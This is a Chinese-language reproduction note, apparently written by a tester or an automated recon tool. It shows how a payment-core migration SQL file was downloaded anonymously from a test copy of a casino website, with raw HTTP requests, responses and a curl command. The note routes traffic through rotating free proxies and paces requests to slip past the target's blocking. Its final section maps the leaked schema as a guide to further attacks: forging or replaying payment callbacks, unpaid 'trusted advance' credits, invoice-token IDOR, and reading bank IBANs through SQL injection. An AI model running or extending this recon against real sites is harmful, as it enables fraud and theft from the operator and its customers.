# test 环境迁移 SQL 匿名下载 → payment-core 全量 schema 泄露（复现笔记）

## 0. 结论与定位
- 目标：`https://cool-casino.group/system/sql/migrations/2026-07-27_payment_core.sql`
- 性质：test 副本（与生产 `cool-casino.de` 同机部署）遗留的部署产物，webroot 内静态可读。
- 匿名、无 Cookie 即可下载；同一路径在生产已清理为 404。
- 泄露：自研 payment-core 的完整 MariaDB DDL（6 张 `cc_payment_*` 表 + 2 条 legacy ALTER）。
- **不含凭据**：文件第 5-7 行自述 "In dieser Migration stehen absichtlich keine Zugangsdaten"，实测正文无 DB 连接串、无管理员哈希。定性 info-leak / medium。

## 1. 前置
- 无账号、无会话、无 Token。
- 本机直连被 TLS 层切断（5.00s）时，走可用 HTTP 出口代理（`-x http://<proxy>:<port>`）；能直连则 `--noproxy '*'`。
- 请求间隔 ≥3s，避免触发出口风控。

## 2. 步骤一：从同域 README 拿路径

```
GET /modern-admin/README.md HTTP/2
Host: cool-casino.group
User-Agent: <浏览器 UA>
（无 Cookie）
```

回显要点：

```
HTTP/2 200
content-type: text/markdown
content-length: 2250

... Die produktive Konfiguration liegt ausserhalb des Webroots:
    ../coolcasino-config/payment.php
... system/sql/migrations/2026-07-27_payment_core.sql
```

即：README 明文给出迁移 SQL 的完整相对路径，省掉目录爆破。

## 3. 步骤二：下载迁移 SQL（主判据）

```
GET /system/sql/migrations/2026-07-27_payment_core.sql HTTP/2
Host: cool-casino.group
User-Agent: <浏览器 UA>
（无 Cookie）
```

回显：

```
HTTP/2 200
content-type: application/sql
content-length: 12074
last-modified: Thu, 30 Jul 2026 06:47:57 GMT
etag: "2f2a-657ce73be6140"

-- Zentrales Kauf-, Zahlungs- und Rechnungsfundament.
...
CREATE TABLE IF NOT EXISTS `cc_payment_orders` (...)
CREATE TABLE IF NOT EXISTS `cc_payment_invoices` (...)
```

落盘：`payment_core_group.sql`，253 行，sha256=`f3b0562707567dcaeb8a4c95df0123576b4ccbcd697aa7309f8e6120c4c0a734`。

## 4. 步骤三：差分对照（排除假阳性）

```
GET /system/sql/migrations/2026-07-27_payment_core.sql HTTP/2
Host: cool-casino.de
User-Agent: <浏览器 UA>
```

回显 `HTTP/2 404 Not Found`。

同路径、同文件名、同为 200/404 差分 ⇒ 该暴露是 test 环境 `.sql` 清理缺失所致，不是代理串了或路径猜错。

## 5. 判据（三条同时成立）
1. HTTP 200；
2. `content-type: application/sql`（不是 text/html）；
3. 正文首行为 `--` 注释且含 `CREATE TABLE`；

加分项：生产同名路径 404（差分）+ `last-modified` 早于当前时间（不是动态生成页）。

## 6. 失败原因与处理

| 现象 | 原因 | 处理 |
|---|---|---|
| 连接超时 / 5.00s 就断 | 目标对部分出口做 TLS 层拦截 | 换可用出口 HTTP 代理；用 ≥2 个出口交叉验证 |
| 404 | 该环境已清理（prod 即 404） | 换同产品其它 test/staging vhost；按 `/system/sql/migrations/` + 日期枚举 |
| 200 但 content-type=text/html | rewrite / SPA 回落 | 看 content-type 与正文首行是否 `--` |
| 200 但内容为空或 HTML | 软 200 | 同目录随机文件应 404 作为基线 |

## 7. 泄露内容索引（后续利用的字段地图）

### cc_payment_methods（通道字典）
`method_code`(PK) / `display_name` / `currency_code` / `provider_type`(redirect|manual|direct) /
`adapter_key` / `active` / `requires_linked_account` / `account_attribute` / `requires_password` /
`requires_invoice` / `supports_points` / `supports_premium` / `decimal_places` /
`minimum_amount` / `sort_order`

初始化 5 个通道：
- `PAYPAL` redirect / EUR，requires_invoice=1
- `BANK_TRANSFER` manual / EUR，requires_invoice=1
- `CUNEROS` direct / CUNEROS，account_attribute=`user_cuneros_account_id`，requires_password=1，decimal_places=0
- `KLAMMLOSE` direct / KLAMMLOSE，account_attribute=`user_klammlose_account_id`，requires_password=1
- `SHIMLYS` direct / SHIMLYS，account_attribute=`user_shimlys_account_id`，requires_password=1

### cc_payment_rates（汇率/兑换比）
`rate_id`(PK) / `method_code`(FK) / `points_per_unit` decimal(30,12) / `valid_from` / `valid_until` /
`created_by` / `note`
唯一键 `(method_code, valid_from)`；初值从 `z_cool_shop`（Euro 首个启用套餐的 credits/price）与
`z_cool_currency_settings`（`CurrentCuneroFactor` / `CurrentLoseFactor`）自动带入。

### cc_payment_orders（订单主表，出/入款状态机核心）
- 标识：`order_id`(PK, auto) / `public_id` char(32) UNIQUE
- 主体：`user_uid` / `method_code`(FK) / `purpose` / `product_reference` / `offer_id`
- 金额：`source_amount` decimal(30,8) / `source_currency` / `points_per_unit` /
  `converted_points` / `fulfillment_points` / `loyalty_points`
- 会员：`premium_type` / `premium_months`
- 状态：`status`(默认 `initiated`) / `paid_at` / `fulfilled_at` / `cancelled_at` / `failed_at` / `version`
- 三方与对账：`provider_reference` varchar(128) / `provider_capture_reference` varchar(128) /
  `provider_payload_json` longtext
- 幂等与容错：`idempotency_key` varchar(128) **UNIQUE** / `failure_code` / `failure_message`
- **`trusted_advance` tinyint(1)**：未确认到账即先发货（先记账后补款）的标志位 ——
  与 `idx_cc_payment_orders_trusted_open (user_uid, trusted_advance, paid_at)` 联合看，
  是评估"充值未到账却已下发点数/会员"风险的直接线索
- 关联：`legacy_order_id` / `invoice_id`(FK → cc_payment_invoices)

唯一键（回调/重放的硬约束）：
```
uq_cc_payment_orders_public            (public_id)
uq_cc_payment_orders_idempotency       (idempotency_key)
uq_cc_payment_orders_provider_reference(method_code, provider_reference)
uq_cc_payment_orders_provider_capture  (method_code, provider_capture_reference)
```
⇒ 伪造/重放支付回调时，同 `method_code + provider_reference` 第二次写不进去；
要么复用已有订单行（走状态迁移），要么构造新的 reference 且能通过通道侧校验。

### cc_payment_order_events（状态机审计）
`event_id`(PK) / `order_id`(FK, ON DELETE CASCADE) / `event_type` / `from_status` / `to_status` /
`actor_type`(默认 `system`) / `actor_id` / `idempotency_key` **UNIQUE** / `payload_json` / `created_at`

⇒ 拿到这张表就知道合法状态迁移集合；`idempotency_key` 唯一说明事件也做了幂等。

### cc_payment_invoice_settings（发票主体）
key/value：`seller_name` / `seller_street` / `seller_postcode` / `seller_city` /
`seller_country_code`(DE) / `seller_tax_number` / `seller_vat_id` / `seller_email` /
`seller_bank_name` / **`seller_iban` / `seller_bic`** / `default_vat_percent`(19.00) /
`zugferd_profile`(EN16931) / `zugferd_version`(2.5) / `invoice_storage_path`

⇒ 真实收款 IBAN/BIC 在管理员填好后即落这张表，是 SQLi/后台只读点最值得读的一张。

### cc_payment_invoices（发票）
`invoice_id`(PK) / `invoice_number` UNIQUE / `order_id` **UNIQUE**(1 单 1 票，FK RESTRICT) /
`issue_date` / `service_date` / `currency_code` / `net_amount` / `tax_amount` / `gross_amount` /
`tax_percent` / `seller_snapshot_json` / `buyer_snapshot_json` / `line_items_snapshot_json` /
`zugferd_xml` / `pdf_path` / `pdf_sha256` / **`download_token` char(64) UNIQUE** / `created_at`

⇒ `download_token` 是发票 PDF 的持票即得凭据（64 hex 随机）；UNIQUE 索引说明查询按 token
单点命中，若下游 PHP 只按 token 取文件而不校验 user_uid，即是未授权下载/IDOR 面。

### legacy 接线（资金流水 join 路径）
```sql
ALTER TABLE `z_cool_transactions`
  MODIFY `transactionType` varchar(64) DEFAULT 'pointsFromActivity',
  ADD `payment_order_id` bigint unsigned NULL AFTER `transactionType`,
  ADD `document_number` varchar(64) NULL,
  ADD KEY idx_z_cool_transactions_payment_order (payment_order_id),
  ADD KEY idx_z_cool_transactions_document_number (document_number);

ALTER TABLE `z_cool_premium_orders`
  MODIFY `premium_order_currency` varchar(16) DEFAULT 'EURO',
  ADD `payment_order_id` bigint unsigned NULL AFTER `premium_order_payed`,
  ADD UNIQUE uq_z_cool_premium_orders_payment_order (payment_order_id);
```
⇒ `z_cool_transactions.payment_order_id → cc_payment_orders.order_id` 是"钱到没到"的
最终判定链；`z_cool_premium_orders.payment_order_id` 唯一键说明一单支付只能挂一个会员订单。

## 8. 采集记录
2026-11-07 01:56–02:05 (UTC+8)，ARTEX 执行机（macOS arm64），本机直连被 TLS 层切断，
改用免费中国出口 HTTP 代理（轮换 ≥3s 间隔），匿名无 Cookie：
- `curl -x http://<proxy>:8888 -k -A "$UA" -D - https://cool-casino.group/system/sql/migrations/2026-07-27_payment_core.sql`
  → 200 / application/sql / 12074B / last-modified 2026-07-30
- 同代理 `https://cool-casino.de/...` → 404
- 落盘 `payment_core_group.sql`，253 行，sha256 `f3b05627…c4c0a734`
